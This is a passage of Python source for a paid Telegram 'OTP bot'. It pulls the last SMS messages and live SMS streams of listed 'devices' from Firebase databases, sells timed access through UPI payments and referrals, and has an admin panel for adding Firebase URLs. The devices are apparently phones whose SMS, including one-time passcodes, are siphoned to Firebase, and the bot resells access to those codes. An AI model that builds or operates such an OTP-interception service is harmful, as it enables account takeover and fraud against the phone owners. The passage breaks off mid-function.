            styled_button("📩 LAST 5 SMS", f"lastsms:{device_id}", "primary"),
            styled_button("📱 CHANGE NUMBER", "next_number", "success"),
        ],
        [styled_button("↩ BACK TO DEVICE LIST", f"devpage:{page}", "danger")],
    ])

    await send_blockquote(context.bot, chat_id, text, reply_markup=kb)

    stop_sms_monitor(uid)
    baseline = set()
    try:
        pairs = await fetch_last_sms(info.get("fb_url", ""), real_cid, limit=50)
        baseline = {_msg_fingerprint(k, m) for k, m in pairs}
    except Exception:
        pass
    start_sms_monitor(context.bot, uid, chat_id, device_id,
                      unlimited=True, baseline_fingerprints=baseline,
                      fb_url=info.get("fb_url", ""))


async def copynum_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer("✅ Number copied!", show_alert=False)
    phone = q.data.split(":", 1)[1]
    try:
        await context.bot.send_message(
            chat_id=q.from_user.id,
            text=f"<code>{phone}</code>", parse_mode="HTML")
    except Exception:
        pass


async def lastsms_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    uid = q.from_user.id
    chat_id = q.message.chat_id
    await q.answer()
    if not await require_access_or_send(update, context, chat_id=chat_id):
        return
    touch_sms_monitor(uid)
    device_id = q.data.split(":", 1)[1]
    sess = await _ensure_session(uid)
    info = sess.get("devices", {}).get(device_id) or _all_valid_devices().get(device_id) or {}
    fb_url = info.get("fb_url", "")
    real_cid = info.get("real_cid", device_id)
    tag = info.get("fb_tag", "?")
    pairs = await fetch_last_sms(fb_url, real_cid, limit=5)
    if not pairs:
        await send_blockquote(context.bot, chat_id,
            f"📭 𝐍𝐎 𝐒𝐌𝐒 𝐅𝐎𝐔𝐍𝐃\n\n📱 {info.get('phone', '—')} • 🌐 {tag}\n⚡")
        return
    lines = ["📩 𝐋𝐀𝐒𝐓 𝟓 𝐒𝐌𝐒\n"]
    for i, (ts_key, m) in enumerate(pairs, 1):
        sender = _extract_msg_sender(m)
        body = _extract_msg_body(m) or "(no body)"
        when = _extract_msg_time(m, ts_key)
        lines.append(f"{i}. {sender} ({when})\n{body}\n")
    lines.append("⚡")
    await send_blockquote(context.bot, chat_id, "\n".join(lines))


async def new_or_next_number(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    uid = q.from_user.id
    chat_id = q.message.chat_id
    await q.answer()
    if not await require_access_or_send(update, context, chat_id=chat_id):
        return
    touch_sms_monitor(uid)
    sess = await _ensure_session(uid)
    devs = _all_valid_devices()
    if not devs:
        await refresh_global_device_cache()
        devs = _all_valid_devices()
    if not devs:
        await send_blockquote(context.bot, chat_id,
            "⚠️ 𝐍𝐎 𝐎𝐓𝐏 𝐀𝐂𝐓𝐈𝐕𝐄 𝐍𝐔𝐌𝐁𝐄𝐑𝐒\n⚡")
        return
    keys = list(devs.keys())
    prev = sess.get("current_device")
    candidates = [k for k in keys if k != prev] or keys
    chosen_key = random.choice(candidates)
    info = devs[chosen_key]
    sess["current_device"] = chosen_key
    sess["devices"] = devs
    sess["device_list"] = keys

    await _show_device_panel(context, uid, chat_id, chosen_key, info,
                              page=sess.get("page", 0))


# ============================================================
# REFER / PROFILE / BUY
# ============================================================
async def refer_earn_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    uid = q.from_user.id
    chat_id = q.message.chat_id
    await q.answer()
    rec = _ensure_user_record(uid)
    count = rec.get("referral_count", 0)
    ref_link = f"https://t.me/{BOT_USERNAME}?start=ref_{uid}"
    share_url = f"https://t.me/share/url?url={ref_link}&text=Join%20OTP%20Bot"
    support = BOT_SETTINGS.get("support_username", "ExoraSupport").lstrip("@")
    text = (
        "🎁 𝐑𝐄𝐅𝐄𝐑 & 𝐄𝐀𝐑𝐍\n\n"
        "1 𝐑𝐄𝐅𝐄𝐑 = 30 𝐌𝐈𝐍𝐔𝐓𝐄𝐒\n"
        f"𝐂𝐔𝐑𝐑𝐄𝐍𝐓 𝐑𝐄𝐅𝐄𝐑𝐑𝐀𝐋𝐒 : {count}\n\n"
        "🔗 𝐘𝐎𝐔𝐑 𝐋𝐈𝐍𝐊 (𝐭𝐚𝐩 𝐭𝐨 𝐜𝐨𝐩𝐲) :\n"
        f"<code>{ref_link}</code>\n⚡"
    )
    kb = InlineKeyboardMarkup([
        [styled_button("📋 COPY LINK", "copy_reflink", "success")],
        [InlineKeyboardButton("⬆️ SHARE WITH FRIENDS", url=share_url)],
        [InlineKeyboardButton(f"CONTACT @{support}", url=f"https://t.me/{support}")],
        [styled_button("↩ BACK", "back_main", "danger")],
    ])
    await send_blockquote(context.bot, chat_id, text, reply_markup=kb)


async def copy_reflink_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer("✅ Link copied!", show_alert=False)


async def profile_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    uid = q.from_user.id
    chat_id = q.message.chat_id
    await q.answer()
    rec = _ensure_user_record(uid)
    name = q.from_user.first_name or "User"
    remain = format_remaining_time(uid)
    ref_count = rec.get("referral_count", 0)
    support = BOT_SETTINGS.get("support_username", "ExoraSupport").lstrip("@")
    text = (
        "👤 𝐏𝐑𝐎𝐅𝐈𝐋𝐄\n\n"
        f"𝐍𝐀𝐌𝐄 : {name}\n"
        f"𝐈𝐃 : {uid}\n"
        f"𝐀𝐂𝐂𝐄𝐒𝐒 : {remain}\n"
        f"𝐑𝐄𝐅𝐄𝐑𝐑𝐀𝐋𝐒 : {ref_count}\n⚡"
    )
    kb = InlineKeyboardMarkup([
        [styled_button("🎁 REFER & EARN", "refer_earn", "success")],
        [InlineKeyboardButton(f"CONTACT @{support}", url=f"https://t.me/{support}")],
        [styled_button("↩ BACK", "back_main", "danger")],
    ])
    await send_blockquote(context.bot, chat_id, text, reply_markup=kb)


async def buy_access_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    chat_id = q.message.chat_id
    await q.answer()
    await send_blockquote(
        context.bot, chat_id,
        "🛒 𝐒𝐄𝐋𝐄𝐂𝐓 𝐏𝐀𝐂𝐊𝐀𝐆𝐄\n⚡",
        reply_markup=packages_kb())


async def pkg_select_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    uid = q.from_user.id
    chat_id = q.message.chat_id
    await q.answer()
    plan_key = q.data.split(":", 1)[1]
    pkgs = BOT_SETTINGS.get("packages", DEFAULT_PACKAGES)
    plan = pkgs.get(plan_key)
    if not plan:
        await send_blockquote(context.bot, chat_id, "❌ Invalid package.\n⚡")
        return
    sess = await _ensure_session(uid)
    sess["pending_plan"] = plan_key
    hours = plan.get("hours", 0)
    price = plan.get("price", 0)
    text = (
        "🛒 𝐏𝐋𝐀𝐍 𝐒𝐄𝐋𝐄𝐂𝐓𝐄𝐃\n\n"
        f"⏱️ 𝐃𝐔𝐑𝐀𝐓𝐈𝐎𝐍 : {hours} 𝐇𝐨𝐮𝐫𝐬\n"
        f"💰 𝐏𝐑𝐈𝐂𝐄 : ₹{price}\n\n"
        "𝐏𝐚𝐲𝐦𝐞𝐧𝐭 𝐦𝐞𝐭𝐡𝐨𝐝 𝐬𝐞𝐥𝐞𝐜𝐭 𝐤𝐚𝐫𝐞𝐢𝐧:\n⚡"
    )
    await send_blockquote(
        context.bot, chat_id, text,
        reply_markup=plan_selected_kb(plan_key, int(price)))


async def pay_upi_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    uid = q.from_user.id
    chat_id = q.message.chat_id
    await q.answer()
    plan_key = q.data.split(":", 1)[1]
    pkgs = BOT_SETTINGS.get("packages", DEFAULT_PACKAGES)
    plan = pkgs.get(plan_key)
    if not plan:
        await send_blockquote(context.bot, chat_id, "❌ Invalid package.\n⚡")
        return
    upi = BOT_SETTINGS.get("upi_id", "") or "NOT AVAILABLE"
    qr_file_id = BOT_SETTINGS.get("qr_file_id", "")
    order_id = "REQ" + str(int(time.time() * 1000))
    sess = await _ensure_session(uid)
    sess["pending_plan"] = plan_key
    order = {
        "order_id": order_id,
        "telegram_id": uid,
        "plan_key": plan_key,
        "plan_label": plan.get("label", f"{plan.get('hours', 0)} Hours"),
        "hours": plan.get("hours", 0),
        "price": plan.get("price", 0),
        "status": "pending",
    }
    PAYMENTS_DB[order_id] = order
    _save_payments_db()

    caption = (
        f"<blockquote>💳 𝐔𝐏𝐈 𝐏𝐀𝐘𝐌𝐄𝐍𝐓\n\n"
        f"𝐎𝐑𝐃𝐄𝐑 𝐈𝐃 : {order_id}\n"
        f"𝐀𝐌𝐎𝐔𝐍𝐓 : ₹{plan.get('price', 0)}\n"
        f"𝐃𝐔𝐑𝐀𝐓𝐈𝐎𝐍 : {plan.get('hours', 0)} 𝐇𝐨𝐮𝐫𝐬\n\n"
        f"1. 𝐐𝐑 𝐬𝐜𝐚𝐧 𝐤𝐚𝐫𝐨\n"
        f"2. 𝐏𝐚𝐲𝐦𝐞𝐧𝐭 𝐤𝐚𝐫𝐨\n"
        f"3. 𝐒𝐜𝐫𝐞𝐞𝐧𝐬𝐡𝐨𝐭 𝐛𝐡𝐞𝐣𝐨\n⚡</blockquote>"
    )
    kb = payment_kb(plan_key)
    if qr_file_id:
        await send_photo_new(context.bot, chat_id, qr_file_id, caption, reply_markup=kb)
    else:
        await send_new_message(context.bot, chat_id, caption, reply_markup=kb)


async def submit_proof_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    uid = q.from_user.id
    chat_id = q.message.chat_id
    await q.answer()
    plan_key = q.data.split(":", 1)[1]
    context.user_data["awaiting_proof_plan"] = plan_key
    await send_blockquote(
        context.bot, chat_id,
        "📸 𝐒𝐜𝐫𝐞𝐞𝐧𝐬𝐡𝐨𝐭 𝐛𝐡𝐞𝐣𝐨:\n⚡")


async def handle_payment_photo(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    chat_id = update.effective_chat.id
    plan_key = context.user_data.get("awaiting_proof_plan")
    if not plan_key:
        return
    if not update.message or not update.message.photo:
        return
    context.user_data.pop("awaiting_proof_plan", None)
    pkgs = BOT_SETTINGS.get("packages", DEFAULT_PACKAGES)
    plan = pkgs.get(plan_key)
    if not plan:
        return
    order_id = None
    for oid, o in PAYMENTS_DB.items():
        if (o.get("telegram_id") == uid and o.get("plan_key") == plan_key
                and o.get("status") == "pending"):
            order_id = oid
            break
    if not order_id:
        order_id = "REQ" + str(int(time.time() * 1000))
        PAYMENTS_DB[order_id] = {
            "order_id": order_id,
            "telegram_id": uid,
            "plan_key": plan_key,
            "plan_label": plan.get("label", f"{plan.get('hours', 0)} Hours"),
            "hours": plan.get("hours", 0),
            "price": plan.get("price", 0),
            "status": "pending",
        }
    PAYMENTS_DB[order_id]["screenshot_file_id"] = update.message.photo[-1].file_id
    _save_payments_db()

    await send_blockquote(
        context.bot, chat_id,
        "📸 𝐒𝐜𝐫𝐞𝐞𝐧𝐬𝐡𝐨𝐭 𝐫𝐞𝐜𝐞𝐢𝐯𝐞𝐝\n\n"
        f"🆔 {order_id}\n"
        f"📦 {plan.get('label')}\n"
        f"💰 ₹{plan.get('price')}\n\n"
        "⏳ 𝐀𝐝𝐦𝐢𝐧 𝐚𝐩𝐩𝐫𝐨𝐯𝐚𝐥 𝐤𝐚 𝐢𝐧𝐭𝐞𝐳𝐚𝐚𝐫 𝐡𝐚𝐢.\n⚡")

    admin_caption = (
        f"💳 𝐍𝐞𝐰 𝐏𝐚𝐲𝐦𝐞𝐧𝐭 𝐑𝐞𝐪𝐮𝐞𝐬𝐭\n\n"
        f"🆔 {order_id}\n"
        f"👤 User: {update.effective_user.first_name or 'User'}\n"
        f"🆔 User ID: {uid}\n"
        f"📦 Plan: {plan.get('label')}\n"
        f"⏳ Hours: {plan.get('hours')} Hours\n"
        f"💰 Amount: ₹{plan.get('price')}"
    )
    kb = InlineKeyboardMarkup([
        [
            styled_button("✅ Approve", f"pay_approve:{order_id}", "success"),
            styled_button("❌ Reject", f"pay_reject:{order_id}", "danger"),
        ]
    ])
    for adm in ADMIN_IDS:
        try:
            await context.bot.send_photo(
                chat_id=adm,
                photo=update.message.photo[-1].file_id,
                caption=admin_caption,
                reply_markup=kb)
        except Exception as exc:
            logger.warning("admin payment notify failed: %s", exc)


# ============================================================
# PAYMENT DECISION
# ============================================================
async def payment_decision_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    uid = q.from_user.id
    if uid not in ADMIN_IDS:
        await q.answer("Admin only.", show_alert=True)
        return
    action, order_id = q.data.split(":", 1)
    order = PAYMENTS_DB.get(order_id)
    if not order:
        await q.answer("Order not found.", show_alert=True)
        return
    if order.get("status") != "pending":
        await q.answer(f"Already {order.get('status')}.", show_alert=True)
        return
    await q.answer()

    target = order["telegram_id"]
    hours = int(order.get("hours", 0))
    price = order.get("price", 0)
    label = order.get("plan_label", "Plan")

    if action == "pay_approve":
        order["status"] = "approved"
        _save_payments_db()
        grant_access(target, hours * 3600)
        remain = format_remaining_time(target)
        await send_blockquote(
            context.bot, target,
            "✅ 𝐏𝐀𝐘𝐌𝐄𝐍𝐓 𝐀𝐏𝐏𝐑𝐎𝐕𝐄𝐃\n\n"
            f"📦 𝐏𝐥𝐚𝐧 : {label}\n"
            f"💰 𝐀𝐦𝐨𝐮𝐧𝐭 : ₹{price}\n\n"
            f"⏳ 𝐀𝐂𝐂𝐄𝐒𝐒 : {remain}\n⚡",
            reply_markup=main_menu_kb(target))
        await send_blockquote(
            context.bot, q.message.chat_id,
            f"✅ 𝐀𝐏𝐏𝐑𝐎𝐕𝐄𝐃\n\n🆔 {order_id}\n👤 User: {target}\n📦 {label} ({hours}h)\n💰 ₹{price}\n⚡")
    else:
        order["status"] = "rejected"
        _save_payments_db()
        await send_blockquote(
            context.bot, target,
            "❌ 𝐏𝐀𝐘𝐌𝐄𝐍𝐓 𝐑𝐄𝐉𝐄𝐂𝐓𝐄𝐃\n\n"
            "Aapne sahi screenshot nahi bheja ya Admin ne reject kar diya.\n⚡")
        await send_blockquote(
            context.bot, q.message.chat_id,
            f"❌ 𝐑𝐄𝐉𝐄𝐂𝐓𝐄𝐃\n\n🆔 {order_id}\n👤 User: {target}\n⚡")


# ============================================================
# LEADERBOARD
# ============================================================
def _leaderboard_data() -> List[Tuple[str, int]]:
    rows = []
    for uid_s, rec in REFERRAL_DB.items():
        cnt = int(rec.get("referral_count", 0))
        if cnt > 0:
            name = rec.get("first_name") or rec.get("username") or uid_s
            rows.append((str(name), cnt))
    rows.sort(key=lambda x: x[1], reverse=True)
    return rows


async def leaderboard_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    chat_id = q.message.chat_id
    try:
        page = int(q.data.split(":", 1)[1])
    except Exception:
        page = 0
    rows = _leaderboard_data()
    per_page = 10
    total_pages = max(1, (len(rows) + per_page - 1) // per_page)
    page = max(0, min(page, total_pages - 1))
    chunk = rows[page * per_page:(page + 1) * per_page]
    lines = ["🏆 𝐋𝐄𝐀𝐃𝐄𝐑𝐁𝐎𝐀𝐑𝐃\n"]
    if not chunk:
        lines.append("No referrals yet.")
    else:
        for idx, (name, cnt) in enumerate(chunk, start=page * per_page + 1):
            lines.append(f"{idx}. {name} — {cnt} refs")
    lines.append("⚡")
    kb = InlineKeyboardMarkup([
        [
            styled_button(f"📄 {page + 1}/{total_pages}", "noop", "primary"),
            styled_button("NEXT ▶️", f"leaderboard:{page + 1}", "primary"),
        ],
        [
            styled_button("🔄 REFRESH", f"leaderboard:{page}", "success"),
            styled_button("↩ BACK", "buy_access", "danger"),
        ],
    ])
    await send_blockquote(context.bot, chat_id, "\n".join(lines), reply_markup=kb)


async def back_main_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    uid = q.from_user.id
    chat_id = q.message.chat_id
    await q.answer()
    if not await require_access_or_send(update, context, chat_id=chat_id):
        return
    touch_sms_monitor(uid)
    await send_blockquote(
        context.bot, chat_id,
        welcome_text(uid, q.from_user.first_name or "User"),
        reply_markup=main_menu_kb(uid))


# ============================================================
# ADMIN PANEL
# ============================================================
def admin_panel_kb() -> InlineKeyboardMarkup:
    maint = "🔴 MAINTENANCE ON" if maintenance_mode else "🟢 MAINTENANCE OFF"
    capt = "🔐 CAPTCHA ON" if captcha_enabled else "🔓 CAPTCHA OFF"
    return InlineKeyboardMarkup([
        [
            styled_button("🔥 FIREBASE DBS", "adm_fb", "primary"),
            styled_button("👥 USERS", "adm_users", "primary"),
        ],
        [
            styled_button("💰 PRICING PLANS", "adm_plans", "success"),
            styled_button("📢 BROADCAST", "adm_broadcast", "success"),
        ],
        [
            styled_button("💳 SET UPI", "adm_set_upi", "success"),
            styled_button("📸 SET QR", "adm_set_qr", "success"),
        ],
        [
            styled_button("📢 OTP GROUP", "adm_otp_group", "primary"),
            styled_button("🔗 CHANNELS", "adm_channels", "primary"),
        ],
        [
            styled_button(maint, "adm_toggle_maint", "danger"),
            styled_button(capt, "adm_toggle_captcha", "primary"),
        ],
        [
            styled_button("🎁 GIFT ACCESS", "adm_gift", "success"),
            styled_button("📊 STATS", "adm_stats", "primary"),
        ],
        [
            styled_button("📞 SET CONTACT", "adm_set_contact", "primary"),
        ],
        [styled_button("🏠 MENU", "back_main", "danger")],
    ])


async def admin_panel_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    if q.from_user.id not in ADMIN_IDS:
        await q.answer("Admin only.", show_alert=True)
        return
    await q.answer()
    await send_blockquote(
        context.bot, q.message.chat_id,
        "👑 𝐀𝐃𝐌𝐈𝐍 𝐏𝐀𝐍𝐄𝐋\n\n𝐒𝐞𝐥𝐞𝐜𝐭 𝐚𝐧 𝐚𝐜𝐭𝐢𝐨𝐧:",
        reply_markup=admin_panel_kb())


async def admin_generic_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    uid = q.from_user.id
    chat_id = q.message.chat_id
    if uid not in ADMIN_IDS:
        await q.answer("Admin only.", show_alert=True)
        return
    await q.answer()
    data = q.data

    if data == "adm_toggle_maint":
        global maintenance_mode
        maintenance_mode = not maintenance_mode
        _save_bool(MAINTENANCE_FILE, maintenance_mode)
        await send_blockquote(context.bot, chat_id,
            "🛠️ 𝐁𝐎𝐓 𝐌𝐀𝐈𝐍𝐓𝐄𝐍𝐀𝐍𝐂𝐄 𝐎𝐍 ⚙️" if maintenance_mode
            else "✅ 𝐁𝐎𝐓 𝐌𝐀𝐈𝐍𝐓𝐄𝐍𝐀𝐍𝐂𝐄 𝐎𝐅𝐅 ⚙️",
            reply_markup=admin_panel_kb())
        return

    if data == "adm_toggle_captcha":
        global captcha_enabled
        captcha_enabled = not captcha_enabled
        _save_bool(CAPTCHA_STATE_FILE, captcha_enabled)
        await send_blockquote(context.bot, chat_id,
            f"🔐 𝐂𝐀𝐏𝐓𝐂𝐇𝐀 : {'𝐎𝐍' if captcha_enabled else '𝐎𝐅𝐅'}",
            reply_markup=admin_panel_kb())
        return

    if data == "adm_stats":
        total_users = len(known_users)
        trial_users = sum(1 for r in REFERRAL_DB.values() if r.get("new_trial_used"))
        active_users = sum(1 for u in known_users if has_access(u))
        active_devices = len(_all_valid_devices())
        text = (
            "📊 𝐁𝐎𝐓 𝐒𝐓𝐀𝐓𝐈𝐒𝐓𝐈𝐂𝐒\n\n"
            f"👥 Total Users : {total_users}\n"
            f"🟢 Active Users : {active_users}\n"
            f"🎁 Trial Used : {trial_users}\n"
            f"📱 OTP Active Numbers : {active_devices}\n"
            f"🔥 Firebases : {len(global_fb_list)}\n"
            f"📢 Force-Join Channels : {len(REQUIRED_CHANNELS)}\n"
            f"📨 Active Monitors : {len(sms_monitor_tasks)}\n"
            f"🔐 Captcha : {'ON' if captcha_enabled else 'OFF'}\n⚡"
        )
        await send_blockquote(context.bot, chat_id, text, reply_markup=admin_panel_kb())
        return

    if data == "adm_fb":
        lines = ["📋 𝐌𝐀𝐍𝐀𝐆𝐄 𝐅𝐈𝐑𝐄𝐁𝐀𝐒𝐄𝐒\n"]
        if not global_fb_list:
            lines.append("Koi Firebase add nahi hai.")
        else:
            per_fb = global_device_cache.get("per_fb", {}) or {}
            for url, tag in global_fb_list:
                c = per_fb.get(tag) or {}
                lines.append(f"🔥 {tag} — 🟢 OTP: {c.get('online', 0)}")
        lines.append(f"\nTotal: {len(global_fb_list)}/{MAX_FIREBASES}\n⚡")
        rows = []
        for i, (url, tag) in enumerate(global_fb_list):
            rows.append([
                styled_button(f"🔄 Refresh {tag}", f"adm_fb_refresh:{i}", "success"),
                styled_button(f"🗑 Del {tag}", f"adm_fb_del_confirm:{i}", "danger"),
            ])
        if len(global_fb_list) < MAX_FIREBASES:
            rows.append([styled_button("➕ ADD FIREBASE", "adm_fb_add", "success")])
        rows.append([styled_button("↩ BACK", "admin_panel", "danger")])
        await send_blockquote(context.bot, chat_id, "\n".join(lines),
                              reply_markup=InlineKeyboardMarkup(rows))
        return

    if data == "adm_fb_add":
        context.user_data["admin_action"] = "adm_add_fb"
        await send_blockquote(context.bot, chat_id,
            "➕ 𝐀𝐃𝐃 𝐅𝐈𝐑𝐄𝐁𝐀𝐒𝐄\n\nFirebase URL bhejo:\n`https://xxx-default-rtdb.firebaseio.com`\n⚡")
        return

    if data.startswith("adm_fb_refresh:"):
        await refresh_global_device_cache()
        await send_blockquote(context.bot, chat_id,
            "✅ 𝐅𝐈𝐑𝐄𝐁𝐀𝐒𝐄 𝐂𝐀𝐂𝐇𝐄 𝐑𝐄𝐅𝐑𝐄𝐒𝐇𝐄𝐃\n⚡",
            reply_markup=admin_panel_kb())
        return

    if data.startswith("adm_fb_del_confirm:"):
        idx = int(data.split(":", 1)[1])
        if 0 <= idx < len(global_fb_list):
            _, tag = global_fb_list[idx]
            kb = InlineKeyboardMarkup([
                [
                    styled_button("✅ YES DELETE", f"adm_fb_del_yes:{idx}", "danger"),
                    styled_button("❌ CANCEL", "adm_fb", "primary"),
                ]
            ])
            await send_blockquote(context.bot, chat_id,
                f"⚠️ 𝐃𝐄𝐋𝐄𝐓𝐄 {tag}?\n\nPakka delete karna hai?\n⚡", reply_markup=kb)
        return

    if data.startswith("adm_fb_del_yes:"):
        idx = int(data.split(":", 1)[1])
        if 0 <= idx < len(global_fb_list):
            removed = global_fb_list.pop(idx)
            _retag_global_firebases()
            _save_global_firebases()
            await send_blockquote(context.bot, chat_id,
                f"🗑 𝐃𝐄𝐋𝐄𝐓𝐄𝐃 : {removed[1]}\n⚡",
                reply_markup=admin_panel_kb())
        return

    if data == "adm_set_upi":
        context.user_data["admin_action"] = "adm_set_upi"
        current = BOT_SETTINGS.get("upi_id", "") or "Not set"
        await send_blockquote(context.bot, chat_id,
            f"💳 𝐒𝐄𝐓 𝐔𝐏𝐈\n\nCurrent: {current}\n\nNaya UPI ID bhejo:\n⚡")
        return

    if data == "adm_set_qr":
        context.user_data["admin_action"] = "adm_set_qr"
        await send_blockquote(context.bot, chat_id,
            "📸 𝐒𝐄𝐓 𝐐𝐑\n\nQR code ki photo bhejo:\n⚡")
        return

    if data == "adm_otp_group":
        context.user_data["admin_action"] = "adm_set_otp_group"
        current = BOT_SETTINGS.get("otp_group_id", "") or "Not set"
        await send_blockquote(context.bot, chat_id,
            f"📢 𝐎𝐓𝐏 𝐆𝐑𝐎𝐔𝐏\n\nCurrent: {current}\n\n"
            "Group ID (e.g. -1001234567890) ya @username bhejo:\n"
            "⚠️ Bot ko group me Admin banana zaroori hai!\n⚡")
        return

    if data == "adm_set_contact":
        context.user_data["admin_action"] = "adm_set_contact"
        current = BOT_SETTINGS.get("support_username", "ExoraSupport")
        await send_blockquote(context.bot, chat_id,
            f"📞 𝐒𝐄𝐓 𝐂𝐎𝐍𝐓𝐀𝐂𝐓 𝐔𝐒𝐄𝐑𝐍𝐀𝐌𝐄\n\nCurrent: @{current}\n\n"
            "Naya support username bhejo:\n⚡")
        return

    if data == "adm_channels":
        lines = ["🔗 𝐅𝐎𝐑𝐂𝐄-𝐉𝐎𝐈𝐍 𝐂𝐇𝐀𝐍𝐍𝐄𝐋𝐒\n"]
        rows = []
        for i, ch in enumerate(REQUIRED_CHANNELS):
            ch_label = str(ch.get('label', ch['id']))
            lines.append(f"{i+1}. {ch_label}")
            rows.append([styled_button(f"🗑 REMOVE {ch_label[:30]}",
                                       f"adm_ch_del:{i}", "danger")])
        rows.append([styled_button("➕ ADD CHANNEL", "adm_ch_add", "success")])
        rows.append([styled_button("↩ BACK", "admin_panel", "danger")])
        if not REQUIRED_CHANNELS:
            lines.append("No channels configured.")
        lines.append("⚡")
        await send_blockquote(context.bot, chat_id, "\n".join(lines),
                              reply_markup=InlineKeyboardMarkup(rows))
        return

    if data == "adm_ch_add":
        context.user_data["admin_action"] = "adm_add_channel"
        await send_blockquote(context.bot, chat_id,
            "➕ 𝐀𝐃𝐃 𝐂𝐇𝐀𝐍𝐍𝐄𝐋\n\nChannel username bhejo (e.g. @mychannel):\n⚡")
        return

    if data.startswith("adm_ch_del:"):
        idx = int(data.split(":", 1)[1])
        if 0 <= idx < len(REQUIRED_CHANNELS):
            removed = REQUIRED_CHANNELS.pop(idx)
            _save_required_channels()
            await send_blockquote(context.bot, chat_id,
                f"✅ 𝐑𝐄𝐌𝐎𝐕𝐄𝐃 : {removed.get('label')}\n⚡",
                reply_markup=admin_panel_kb())
        return

    if data == "adm_users":
        kb = InlineKeyboardMarkup([
            [styled_button("📊 USER STATS", "adm_user_stats", "primary")],
            [styled_button("🔍 SEARCH USER", "adm_user_search", "primary")],
            [styled_button("🚫 BAN USER", "adm_user_ban", "danger")],
            [styled_button("✅ UNBAN USER", "adm_user_unban", "success")],
            [styled_button("💎 ADD PREMIUM", "adm_user_premium", "success")],
            [styled_button("🗑 REMOVE PREMIUM", "adm_user_revoke", "danger")],
            [styled_button("↩ BACK", "admin_panel", "danger")],
        ])
        await send_blockquote(context.bot, chat_id,
            "👥 𝐔𝐒𝐄𝐑 𝐌𝐀𝐍𝐀𝐆𝐄𝐌𝐄𝐍𝐓\n\nSelect action:\n⚡",
            reply_markup=kb)
        return

    if data == "adm_user_stats":
        total = len(known_users)
        active = sum(1 for u in known_users if has_access(u))
        trials = sum(1 for r in REFERRAL_DB.values() if r.get("new_trial_used"))
        await send_blockquote(context.bot, chat_id,
            f"📊 𝐔𝐒𝐄𝐑 𝐒𝐓𝐀𝐓𝐒\n\n👥 Total: {total}\n🟢 Active: {active}\n🎁 Trial Used: {trials}\n⚡",
            reply_markup=admin_panel_kb())
        return

    if data == "adm_user_search":
        context.user_data["admin_action"] = "adm_user_search"
        await send_blockquote(context.bot, chat_id,
            "🔍 Send Telegram ID or @username:\n⚡")
        return

    if data == "adm_user_ban":
        context.user_data["admin_action"] = "adm_user_ban"
        await send_blockquote(context.bot, chat_id, "🚫 Send Telegram ID to ban:\n⚡")
        return

    if data == "adm_user_unban":
        context.user_data["admin_action"] = "adm_user_unban"
        await send_blockquote(context.bot, chat_id, "✅ Send Telegram ID to unban:\n⚡")
        return

    if data == "adm_user_premium":
        context.user_data["admin_action"] = "adm_user_premium"
        await send_blockquote(context.bot, chat_id,
            "💎 Send: `<telegram_id> <hours>`\nExample: `9004913428 5`\n⚡")
        return

    if data == "adm_user_revoke":
        context.user_data["admin_action"] = "adm_user_revoke"
        await send_blockquote(context.bot, chat_id,
            "🗑 Send Telegram ID to remove premium:\n⚡")
        return

    if data == "adm_gift":
        kb = InlineKeyboardMarkup([
            [styled_button("👤 GIFT SINGLE USER", "adm_gift_single", "primary")],
            [styled_button("👥 GIFT ALL USERS", "adm_gift_all", "success")],
            [styled_button("↩ BACK", "admin_panel", "danger")],
        ])
        await send_blockquote(context.bot, chat_id,
            "🎁 𝐆𝐈𝐅𝐓 𝐀𝐂𝐂𝐄𝐒𝐒\n\nSelect option:\n⚡",
            reply_markup=kb)
        return

    if data == "adm_gift_single":
        context.user_data["admin_action"] = "adm_gift_single"
        await send_blockquote(context.bot, chat_id,
            "👤 Send: `<user_id> <hours>`\nExample: `9004913428 5`\n⚡")
        return

    if data == "adm_gift_all":
        context.user_data["admin_action"] = "adm_gift_all"
        await send_blockquote(context.bot, chat_id,
            "👥 Send hours (e.g. `5`):\n⚡")
        return

    if data == "adm_broadcast":
        context.user_data["admin_action"] = "adm_broadcast"
        await send_blockquote(context.bot, chat_id,
            "📢 𝐁𝐑𝐎𝐀𝐃𝐂𝐀𝐒𝐓\n\nBroadcast message bhejo:\n⚡")
        return

    if data == "adm_plans":
        pkgs = BOT_SETTINGS.get("packages", DEFAULT_PACKAGES)
        lines = ["💰 𝐏𝐑𝐈𝐂𝐈𝐍𝐆 𝐏𝐋𝐀𝐍𝐒\n"]
        for k, p in pkgs.items():
            lines.append(f"• {p.get('label')} — ₹{p.get('price')}")
        lines.append("⚡")
        rows = []
        for k, p in pkgs.items():
            rows.append([styled_button(f"🗑 DELETE {p.get('label')}",
                                       f"adm_plan_del_confirm:{k}", "danger")])
        rows.append([styled_button("➕ ADD PLAN", "adm_plan_add", "success")])
        rows.append([styled_button("↩ BACK", "admin_panel", "danger")])
        await send_blockquote(context.bot, chat_id, "\n".join(lines),
                              reply_markup=InlineKeyboardMarkup(rows))
        return

    if data == "adm_plan_add":
        context.user_data["admin_action"] = "adm_plan_add_hours"
        await send_blockquote(context.bot, chat_id,
            "➕ 𝐀𝐃𝐃 𝐏𝐋𝐀𝐍\n\nStep 1: Kitne Hours ka plan hai?\nExample: `3`\n⚡")
        return

    if data.startswith("adm_plan_del_confirm:"):
        key = data.split(":", 1)[1]
        kb = InlineKeyboardMarkup([
            [
                styled_button("✅ YES DELETE", f"adm_plan_del_yes:{key}", "danger"),
                styled_button("❌ CANCEL", "adm_plans", "primary"),
